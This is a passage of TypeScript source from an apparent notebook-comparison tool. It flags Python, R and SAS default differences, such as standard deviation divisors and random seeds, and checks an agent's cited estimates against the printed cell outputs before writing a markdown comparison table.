    topic: 'A standard deviation',
    python: 'numpy.std divides by n, pandas by n - 1.',
    r: 'sd() divides by n - 1.',
    sas: 'n - 1 by default (VARDEF=DF).',
    same: [['r', 'sas']],
    calls: /\bnp\.std\(|\bnumpy\.std\(|ddof\s*=/i
  },
  {
    id: 'random-draws',
    topic: 'Random draws',
    python:
      "numpy's generator. The same seed draws other samples in each language, so a bootstrap agrees only to its Monte Carlo error.",
    r: "R's own generator, seeded by set.seed.",
    sas: 'Its own generator, seeded by CALL STREAMINIT.',
    same: [],
    calls:
      // Not SAS's RANDOM statement, which names random effects.
      /\brandom\.|random_state|\bseed\b|\bsample\(|bootstrap|n_boot|resample|default_rng|set\.seed|STREAMINIT|\bRAND\(|SURVEYSELECT/i
  }
];

/** A language of the table, from a kernel's language: null for another one. */
export function defaultsLanguage(language: string): DefaultsLanguage | null {
  const lower = language.trim().toLowerCase();
  return lower === 'python' || lower === 'r' || lower === 'sas' ? lower : null;
}

/**
 * The defaults that differ between two languages, for the code of the cells
 * compared: the rows of the table whose defaults are not the same in both,
 * and whose calls the code makes. Two versions of one language share every
 * default.
 */
export function defaultsThatDiffer(
  first: string,
  second: string,
  code: string[]
): ILanguageDefault[] {
  const a = defaultsLanguage(first);
  const b = defaultsLanguage(second);
  if (!a || !b || a === b) {
    return [];
  }
  const text = code.join('\n');
  return LANGUAGE_DEFAULTS.filter(
    row =>
      !row.same.some(
        ([x, y]) => (x === a && y === b) || (x === b && y === a)
      ) && row.calls.test(text)
  );
}

/** One side of an estimate: the cell whose output prints it, and the number. */
export interface IComparedValue {
  /** The cell's label as the agent named it, such as [4]. */
  cell: string;
  /** The number as the agent cited it, or null when that side has no result. */
  text: string | null;
  value: number | null;
  /**
   * Whether the output of that cell prints the number, to the digits cited:
   * null for a side without a result.
   */
  found: boolean | null;
}

export interface IComparisonRow {
  estimate: string;
  first: IComparedValue;
  second: IComparedValue;
  /** The second value less the first, when both have one. */
  difference: number | null;
  note: string | null;
}

/** A notebook of the comparison. */
export interface IComparedNotebook {
  /** Its path from the server's root. */
  path: string;
  /** Its kernel's name in the view, such as "R 4.4.3 (xr)". */
  kernel: string;
  /** The kernel's language: python, R, sas. */
  language: string;
  /** Whether any of its code cells has an output: a notebook saved without them has no results. */
  results: boolean;
}

/** The comparison that a run brings back to the first notebook. */
export interface IComparison {
  first: IComparedNotebook;
  second: IComparedNotebook;
  rows: IComparisonRow[];
  /** The defaults that differ between the two languages, for the cells compared. */
  defaults: ILanguageDefault[];
  /** The packages that the comparison needed and the second kernel lacks. */
  missing: string[];
}

/** A cell of a notebook, as the comparison reads it. */
export interface IComparedCell {
  label: string;
  code: string;
  /** The text of its outputs, errors included. */
  outputs: string;
}

/** The comparison of finish, as the server passes it on. */
export interface IRawComparison {
  rows?: {
    estimate?: unknown;
    first?: { cell?: unknown; value?: unknown };
    second?: { cell?: unknown; value?: unknown };
    note?: unknown;
  }[];
  missing?: unknown;
}

/** Whether a number printed in an output is the number cited, to its digits, with its sign. */
function printedAs(cited: number, digits: number, shown: number): boolean {
  if (cited === 0) {
    return Math.abs(shown) < 0.5 * 10 ** -Math.max(0, digits - 1);
  }
  const rounded = Number(shown.toPrecision(digits));
  return (
    Math.abs(rounded - cited) <=
    1e-9 * Math.max(1, Math.abs(rounded), Math.abs(cited))
  );
}

/**
 * The label of a cell that a row cites, as the view writes it: "2", "[2"
 * and "[2]" are [2], and so are "R [2]" and "Python [2]", the form that the
 * prompt asks for in the answer for a cell of the notebook that the run
 * made. "[ ]" stays the label of a cell that has not run.
 */
function citedLabel(cited: unknown): string {
  const named = String(cited ?? '').trim();
  if (!named) {
    return '';
  }
  const bracketed = named.match(/\[([^[\]]*)\]\s*$/);
  const inner = bracketed
    ? bracketed[1]
    : (named.split(/\s+/).pop() ?? '').replace(/^\[|\]$/g, '');
  return inner.trim() ? `[${inner.trim()}]` : '[ ]';
}

/** A number that an agent cites, checked against the outputs of the cell it names. */
export function checkedValue(
  raw: { cell?: unknown; value?: unknown } | undefined,
  cells: IComparedCell[]
): IComparedValue {
  const cell = citedLabel(raw?.cell);
  const text = String(raw?.value ?? '').trim();
  const [number] = numbersIn(text);
  if (!number) {
    return { cell, text: null, value: null, found: null };
  }
  const found = cells.find(item => item.label === cell);
  const shown = found ? numbersIn(found.outputs) : [];
  return {
    cell,
    text: number.text,
    value: number.value,
    found: shown.some(item =>
      printedAs(number.value, number.digits, item.value)
    )
  };
}

/**
 * The comparison of a run: each estimate that the agent cites, checked
 * against the outputs of the cell it names in each notebook, with the
 * difference that the view computes; the defaults that differ between the
 * two languages, for the code of the cells compared; and the packages that
 * the second kernel lacks. The model names the numbers, and the view checks
 * them: a number that the named output does not print is marked.
 */
export function buildComparison(options: {
  raw: IRawComparison | null | undefined;
  first: IComparedNotebook;
  second: IComparedNotebook;
  firstCells: IComparedCell[];
  secondCells: IComparedCell[];
}): IComparison {
  const { raw, first, second, firstCells, secondCells } = options;
  const rows: IComparisonRow[] = [];
  for (const item of raw?.rows ?? []) {
    if (typeof item?.estimate !== 'string') {
      continue;
    }
    const a = checkedValue(item.first, firstCells);
    const b = checkedValue(item.second, secondCells);
    rows.push({
      estimate: item.estimate,
      first: a,
      second: b,
      difference:
        a.value !== null && b.value !== null ? b.value - a.value : null,
      note: typeof item.note === 'string' && item.note ? item.note : null
    });
  }
  // The code of the cells compared, in both notebooks: every cell of the
  // second, and the cells of the first that a row names, or all of them.
  const named = new Set(rows.map(row => row.first.cell));
  const firstCode = firstCells
    .filter(cell => !rows.length || named.has(cell.label))
    .map(cell => cell.code);
  const code = [...firstCode, ...secondCells.map(cell => cell.code)];
  const missing = Array.isArray(raw?.missing)
    ? raw.missing.filter((name): name is string => typeof name === 'string')
    : [];
  return {
    first,
    second,
    rows,
    defaults: defaultsThatDiffer(first.language, second.language, code),
    missing
  };
}

/** A difference as the comparison writes it: 0 when the two agree, else three significant digits. */
export function differenceText(row: IComparisonRow): string {
  if (row.difference === null) {
    return '';
  }
  const a = row.first.value ?? 0;
  const b = row.second.value ?? 0;
  if (
    Math.abs(row.difference) <=
    1e-12 * Math.max(1, Math.abs(a), Math.abs(b))
  ) {
    return '0';
  }
  const text = Number(row.difference.toPrecision(3)).toString();
  return row.difference > 0 ? `+${text}` : text.replace('-', '−');
}

/**
 * A side of an estimate in the comparison's table: the number and its cell,
 * or that it has none, with the note that says why.
 */
function sideText(
  value: IComparedValue,
  notebook: IComparedNotebook,
  prefix: string,
  note: string | null
): string {
  if (value.text === null) {
    const why = !notebook.results ? 'no outputs saved' : note;
    return why ? `no result: ${why}` : 'no result';
  }
  const cell = value.cell ? ` (${prefix}${value.cell})` : '';
  const shown = value.text.replace(/^-/, '−');
  return value.found
    ? `${shown}${cell}`
    : `${shown}${cell}, not found in that output`;
}

/** Text safe inside a cell of a markdown table. */
export function cellText(text: string): string {
  return text.replace(/\|/g, '\\|').replace(/\n/g, ' ');
}

/**
 * The text cell that a run writes into the first notebook: the estimates
 * side by side with their difference, the defaults that differ, what the
 * second kernel lacks, and the agent's answer.
 */
export function comparisonMarkdown(options: {
  question: string;
  comparison: IComparison;
  answer: string | null;
  /** The cells that the run ran in the second notebook. */
  ran: number;
}): string {
  const { question, comparison, answer, ran } = options;
  const { first, second } = comparison;
  const firstLabel = languageLabel(first.language);
  const secondLabel = languageLabel(second.language);
  const secondName = PathExt.basename(second.path);
  // The second notebook's cells are named with its language, as R [2].
  const prefix =
    firstLabel === secondLabel ? `${secondName} ` : `${secondLabel} `;
  const lines = [
    `## ${question}`,
    '',
    `Whybook's agent ran ${ran === 1 ? '1 cell' : `${ran} cells`} in [${secondName}](${encodeURI(secondName)}), with ${second.kernel}. It cites each estimate from the output of a cell of each notebook, and Whybook checked that the output prints it.`
  ];
  if (!first.results) {
    lines.push(
      '',
      `${PathExt.basename(first.path)} saved no outputs: its side has no results to compare.`
    );
  }
  if (!second.results) {
    lines.push(
      '',
      `${secondName} has no outputs: its side has no results to compare.`
    );
  }
  if (comparison.rows.length) {
    // Two versions of one language are named by their kernels.
    const same = firstLabel === secondLabel;
    const heads = same
      ? [first.kernel, second.kernel]
      : [firstLabel, secondLabel];
    lines.push(
      '',
      `| Estimate | ${cellText(heads[0])} | ${cellText(heads[1])} | Difference |`,
      '| --- | --- | --- | --- |',
      ...comparison.rows.map(row => {
        // A note says why a side has no result, or else why the two differ.
        const missing = row.first.text === null || row.second.text === null;
        const difference = differenceText(row);
        const note = row.note && !missing ? ` (${row.note})` : '';
        return `| ${cellText(row.estimate)} | ${cellText(sideText(row.first, first, '', row.note))} | ${cellText(sideText(row.second, second, prefix, row.note))} | ${cellText(difference + note)} |`;
      })
    );
  }
  if (comparison.defaults.length) {
    lines.push(
      '',
      `**Defaults that differ between ${firstLabel} and ${secondLabel}, for the calls of these cells**`,
      ''
    );
    const of = (language: string) =>
      (defaultsLanguage(language) ?? 'python') as DefaultsLanguage;
    for (const row of comparison.defaults) {
      lines.push(
        `- **${row.topic}.** ${firstLabel}: ${row[of(first.language)]} ${secondLabel}: ${row[of(second.language)]}`
      );
    }
  }
  if (comparison.missing.length) {
    lines.push(
      '',
      `**Missing in ${second.kernel}:** ${comparison.missing.join(', ')}. The agent installs no package.`
    );
  }
  if (answer) {
    lines.push('', `**The agent's answer.** ${answer}`);
  }
  return inertMarkdown(lines.join('\n'), first.path);
}
